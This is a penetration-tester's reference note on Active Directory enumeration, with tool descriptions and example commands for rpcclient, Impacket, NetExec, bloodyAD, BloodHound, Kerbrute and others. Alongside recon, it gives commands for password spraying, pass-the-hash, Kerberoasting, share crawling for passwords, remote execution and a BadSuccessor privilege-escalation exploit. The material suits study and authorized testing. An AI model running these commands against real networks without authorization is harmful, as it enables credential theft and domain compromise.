---
title: "Enumeration & Reconnaissance"
created: 2026-03-11
updated: 2026-12-24
type: technique
tags: [active-directory, exploitation, linux, network, protocols, technique, windows]
---

Active Directory enumeration maps users, groups, shares, permissions and attack paths, mostly over SMB, MSRPC, LDAP and Kerberos. Unlike remote execution, **most enumeration and recon tools do _not_ require administrative credentials.**

- Many work with **low-privileged domain users** or even **anonymous/null sessions** (if allowed).
    
- **Admin creds** reveal more data but are not mandatory.
    

---

## rpcclient (Samba)

**Flow:**

1. Connect to target’s **MSRPC interfaces**
    
    - Over **SMB named pipes (445)**, or
        
    - Directly via **MSRPC over TCP** (135 is only the endpoint mapper; the interface itself is on a dynamic port).
        
2. Query services such as:
    
    - **SAMR** → enumerate users, groups, RID cycling.
        
    - **LSARPC** → domain SID, policy info, SID-to-name lookups.
        
    - **Netlogon** → trust relationships.
        
3. Works with:
    
    - Null sessions (if permitted).
        
    - Domain creds (more detailed output).
        

**Requires:** Null session or valid domain creds.

**Example Commands:**

```bash
rpcclient -U "" -N 10.0.0.5         # Null session
rpcclient -U domain/user 10.0.0.5   # With creds
rpcclient $> enumdomusers
rpcclient $> enumdomgroups
rpcclient $> queryuser 0x3e9         # one user by RID (0x3e9 = 1001)
```
**Transport Stack:**  
`MSRPC over SMB (445) or MSRPC over TCP (135 + dynamic)`

---

## RID Cycling (Technique)

**Flow:**

1. Build SIDs from the domain SID plus sequential RIDs and ask the **LSARPC** interface to translate them to names. (SAMR's `queryuser` with a RID also works, if SAMR access isn't restricted.)
    
2. Each RID reveals account name (user/group).
    
3. Builds full list of domain users/groups.
    

![RID cycling: get the domain SID, then ask for the names of one number after another](../../../Attachments/figures/rid-cycling.svg)

**Requires:** Null session (if allowed) or any low-priv user.

**Example Commands:**

```bash
rpcclient -U "" -N 10.0.0.5
rpcclient $> lsaquery                 # get the domain SID
rpcclient $> lookupsids S-1-5-21-111111111-222222222-333333333-500 S-1-5-21-111111111-222222222-333333333-1000

# Automated
lookupsid.py domain/user:pass@10.0.0.5 5000            # max RID, default 4000
nxc smb 10.0.0.5 -u user -p pass --rid-brute 5000
enum4linux-ng -R -u user -p pass 10.0.0.5
```

**Transport Stack:**  
`MSRPC (LSARPC) over SMB (445)`

---

## smbclient / smbmap

**Flow:**

1. Connect to **SMB (445)**.
    
2. Enumerate available shares (`IPC$`, `SYSVOL`, `NETLOGON`, `C$`, etc.).
    
3. List permissions, browse directories, pull/upload files (if allowed).
    
4. Works with:
    
    - Null sessions.
        
    - Authenticated creds.
        

**Requires:** Null session or valid domain creds.

**Example Commands:**

```bash
smbclient -L //10.0.0.5/ -N
smbclient //10.0.0.5/IPC$ -U domain/user
smbmap -H 10.0.0.5 -u '' -p ''      # Null session
smbmap -H 10.0.0.5 -u user -p pass -d domain.local  # Auth
```

**Transport Stack:**  
`SMB (445/tcp)`

---

## enum4linux / enum4linux-ng

**Flow:**

1. Wrapper script around multiple Samba tools.
    
2. Uses:
    
    - **rpcclient** for users/groups/RIDs.
        
    - **smbclient** for shares.
        
    - **net / nmblookup** for host discovery.
        
    - **LDAP (389/tcp)** for AD queries.
        
3. Consolidates into single domain info dump.
    

**Requires:** Null session or valid domain creds.

**Example Commands:**

```bash
enum4linux -a 10.0.0.5
enum4linux-ng -A -u user -p pass -w domain.local 10.0.0.5   # -w = domain, -d = detailed output
enum4linux-ng -As -oJ results 10.0.0.5                      # skip NetBIOS lookups, save as JSON
```

**Transport Stack:**  
`SMB (445) + MSRPC + optionally LDAP (389)`

---

## Impacket Enumeration Scripts

**Flow:**

1. Python scripts that interact with MSRPC/SMB/LDAP.
    
2. Examples:
    
    - **samrdump.py** → enumerate domain users/groups.
        
    - **lookupsid.py** → SID → username resolution.
        
    - **GetUserSPNs.py** → find service accounts (SPNs) over LDAP. Add `-request` to Kerberoast them.
        
3. Useful for enumeration without needing full exploitation.
    

**Requires:** Null session or valid domain creds (depending on script).

**Example Commands:**

```bash
samrdump.py domain/user:pass@10.0.0.5
lookupsid.py domain/user:pass@10.0.0.5
GetUserSPNs.py domain.local/user:pass -dc-ip 10.0.0.1
```

**Transport Stack:**  
`SMB (445), LDAP (389), Kerberos (88)`

---

## Keimpx

**Flow:**

1. Validate credentials or hashes across multiple SMB hosts.
    
2. Once authentication works, open an interactive SMB shell to browse shares, transfer files, list users or start a command prompt.
    

**Requires:** Valid creds or NTLM hash.

**Example Commands:**

```bash
keimpx.py -t 10.0.0.5 -D domain -U user -P pass            # one host (-p is the port, not the password)
keimpx.py -t 10.0.0.5 -U Administrator --nt=<NT_hash>      # with a hash
keimpx.py -l hosts.txt -c creds.txt -b                     # many hosts and creds, no shell prompt
```

**Transport Stack:**  
`SMB (445)`

---

## Nmap NSE (Nmap Scripting Engine) Scripts for Enumeration

**Flow:**

1. Automates enumeration of SMB/LDAP using scripts.
    
2. Examples:
    
    - **SMB** → `smb-enum-shares.nse`, `smb-os-discovery.nse`.
        
    - **LDAP** → `ldap-search.nse`, `ldap-brute.nse`.
        
3. Can check for vulnerabilities and OS info too.
    

**Requires:** Null session or valid domain creds (depending on script).

**Example Commands:**

```bash
# SMB shares
nmap --script smb-enum-shares.nse -p 445 <target>

# LDAP info
nmap --script ldap-search.nse -p 389 <target>

# LDAP brute-force against AD: no lockout protection, so it WILL lock accounts
nmap --script ldap-brute.nse -p 389 --script-args ldap.upnsuffix=domain.local,userdb=users.txt,passdb=passwd.txt <target>
```
**Transport Stack:**  
`SMB (445), LDAP (389), LDAPS (636)`

---

## ldapsearch

**Flow:**

1. Query Active Directory over LDAP (389) or LDAPS (636).
    
2. Enumerate:
    
    - Users, groups, computers.
        
    - Policies, trusts, attributes.
        
3. Works with:
    
    - Domain user creds (usually).
        
    - Anonymous bind (if allowed).
        
4. A new Server 2025 domain insists on LDAP signing, so a simple bind (`-x`) over plain LDAP fails with `Strong(er) authentication required (8)`. Use LDAPS there.
    

**Requires:** Valid domain user (or anonymous if allowed).

**Example Commands:**

```bash
ldapsearch -x -H ldap://10.0.0.5 -D "domain\user" -w 'Harbor-Slate-27' -b "dc=domain,dc=local"
ldapsearch -x -H ldap://10.0.0.5 -s base -b "" namingContexts  # rootDSE: works anonymously, gives the base DN
ldapsearch -x -H ldap://10.0.0.5 -b "dc=domain,dc=local"   # Try anonymous (blocked by default)
ldapsearch -x -H ldaps://dc01.domain.local -D "user@domain.local" -W -b "dc=domain,dc=local" "(servicePrincipalName=*)" sAMAccountName
```

**Transport Stack:**  
`LDAP (389/tcp) or LDAPS (636/tcp)`

---

## MANSPIDER / SMBCrunch

**Flow:**

1. Crawl SMB shares for interesting files. MANSPIDER searches file names and contents (PDF, DOCX, XLSX, PPTX and text). SMBCrunch is a set of three Perl scripts that find shares, list them recursively and download files.
    
2. Search for keywords like “password”, “secret”, “key”, etc.
    
3. Helps find sensitive data inside large shares.
    

**Requires:** Null session or valid domain creds.

**Example Commands:**

```bash
# MANSPIDER: matches are downloaded to ~/.manspider/loot (-n to disable)
manspider 10.0.0.0/24 -d domain.local -u user -p pass -f passw cred secret      # file names
manspider 10.0.0.5 -d domain.local -u user -p pass -c passw -e docx xlsx txt ps1  # file contents

# SMBCrunch: hunt, list, grab
./SMBHunt.pl -a 'domain\user:pass' -i portscan445.gnmap -o shares_found.txt
./SMBList.pl -c 'domain\user:pass' -s shares_found.txt -o share_listing
grep -i 'password' share_listing/ALL_COMBINED_RESULTS.TXT | ./SMBGrab.pl -s savedfiles
```

**Transport Stack:**  
`SMB (445)`

---

## CrackMapExec (CME) — discontinued, use NetExec

> The repository was archived on December 6, 2023 and its README says it is no longer maintained. **NetExec (`nxc`)** is the maintained continuation and takes the same syntax for the commands below.

**Flow:**

1. Multipurpose framework for **AD enumeration + execution**.
    
2. Can:
    
    - Enumerate users, shares, sessions.
        
    - Spray creds across subnets.
        
    - Pass-the-Hash, Kerberos authentication.
        
    - Execute commands via SMB, WMI, WinRM.
        

**Requires:** Null session (basic), valid creds or hashes for advanced features.

**Example Commands:**

```bash
nxc smb 10.0.0.5 -u '' -p ''         # Null session
nxc smb 10.0.0.5 -u user -p pass --shares
nxc smb 10.0.0.0/24 -u users.txt -p 'Harbor-Slate-27'
nxc smb 10.0.0.5 -u Administrator -H aad3b435b51404eeaad3b435b51404ee:9dd2db8ef66cba8134c36f68aeaa6de8
```

**Transport Stack:**  
`SMB (445), MSRPC (135), WinRM (5985/5986), WMI (135), Kerberos (88)`

---

## NetExec (nxc)

**Flow:**

1. The maintained continuation of CrackMapExec.
    
2. Faster + modular, supports plugins.
    
3. Can:
    
    - Enumerate shares, users, sessions.
        
    - Credential spraying.
        
    - Remote execution via SMB/WMI/WinRM.
        
4. Handles **LDAP signing** automatically — important against DCs that enforce signing (the default for new Server 2025 deployments) and reject unsigned binds.

**Requires:** Null session or valid domain creds/hashes.

**Example Commands:**

```bash
nxc smb 10.0.0.5 --shares
nxc smb 10.0.0.0/24 -u users.txt -p passwords.txt
nxc smb 10.0.0.5 -u user -p pass -x whoami --exec-method smbexec   # needs local admin; default method is wmiexec
nxc ldap DC_IP -u user -p pass --kerberoasting kerb.txt --asreproast asrep.txt
nxc ldap DC_IP -u user -p pass --bloodhound -c All
# LDAP DACL enumeration (useful for finding exploitable OU permissions)
nxc ldap DC_IP -u USER -p PASS -d domain.local -M daclread -o TARGET_DN="OU=SomeOU,DC=domain,DC=local" ACTION=read
```

**Transport Stack:**  
`SMB (445), MSRPC (135), WinRM (5985/5986), WMI (135), LDAP (389)`

---

## bloodyAD

**Flow:**

1. Python-based AD Swiss Army knife for enumeration and exploitation.
    
2. Handles **LDAP signing** and **channel binding** automatically.
    
3. Key capabilities:
    
    - **Enumeration:** Find writable attributes, OU permissions, DACL analysis.
        
    - **Exploitation:** BadSuccessor attack, DACL abuse, attribute manipulation.
        
4. Installed via `uv tool install --python 3.13 git+https://github.com/CravateRouge/bloodyAD`.

**Requires:** Valid domain creds.

**Example Commands:**

```bash
# Find all objects you can write to or create children in
bloodyAD -d domain.local -u USER -p PASS --host DC-FQDN get writable --detail

# Execute BadSuccessor attack (create dMSA impersonating Administrator; needs an unpatched Server 2025 DC, CVE-2025-53779)
bloodyAD -d domain.local -u USER -p PASS --host DC-FQDN add badSuccessor dmsa_name --prepatch
```

See [[BadSuccessor Attack]] for the full exploitation chain.

**Transport Stack:**  
`LDAP (389/tcp), LDAPS (636/tcp)`

---

## BloodHound / SharpHound / PlumHound

**Flow:**

1. Collect AD data (via SharpHound collector).
    
2. Sources:
    
    - **LDAP** → users, groups, trusts, ACLs.
        
    - **MSRPC over SMB** → active sessions, local group members, user rights. By default this needs local admin on each modern Windows host, so a low-priv run mostly returns the LDAP data.
        
    - **LDAP** also covers GPO links, OUs and ADCS templates.
        
3. **BloodHound Community Edition** (the maintained version, by SpecterOps) runs in Docker with a web UI, PostgreSQL and a Neo4j graph database. Upload the collector's zip there → find attack paths. Use the SharpHound version your BloodHound CE offers under Settings → Download Collectors.
    
4. PlumHound turns the Neo4j data into reports for hardening work.
    

**Requires:** Domain creds (low-priv enough).

**Example Commands:**

```bash
SharpHound.exe -c All                          # everything, noisy
SharpHound.exe -c DCOnly                       # only talks to the DC, quieter
SharpHound.exe -c Session --Loop               # repeat session collection for 2 hours
```

**Transport Stack:**  
`LDAP (389), SMB (445), MSRPC (135)`

---

## Kerberos Tools (Kerbrute / Rubeus)

**Flow:**

1. Enumerate domain accounts and tickets.
    
2. **Kerbrute** → brute-force / spray usernames and passwords via AS-REQ.
    
3. **Rubeus** → Kerberoasting, AS-REP roasting, ticket extraction.
    
4. Useful for finding valid accounts + service accounts.
    

**Requires:**

- No creds (for Kerbrute userenum).
    
- Valid low-priv domain account (for Kerberoasting).
    

**Example Commands:**

```bash
kerbrute userenum --dc 10.0.0.1 -d domain.local users.txt
```

`userenum` causes no login failures, so it doesn't lock accounts. It shows up as Event ID 4768 if Kerberos logging is enabled.

**Transport Stack:**  
`Kerberos (88/tcp & udp)`

---

## Related Notes

- [[AD Attack Techniques Summary]]
- [[Credential Extraction & Abuse]]
- [[BadSuccessor Attack]]
- [[Organizational Units and DACLs]]
- [[SMB Protocol]]
- [[LDAP]]

## References

- [BloodHound docs: SharpHound data collection and permissions](https://bloodhound.specterops.io/collect-data/sharphound-data-permissions)
- [NetExec: README](https://github.com/Pennyw0rth/NetExec)
- [Microsoft: LDAP signing for Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing)
- [MANSPIDER: README](https://github.com/blacklanternsecurity/MANSPIDER)
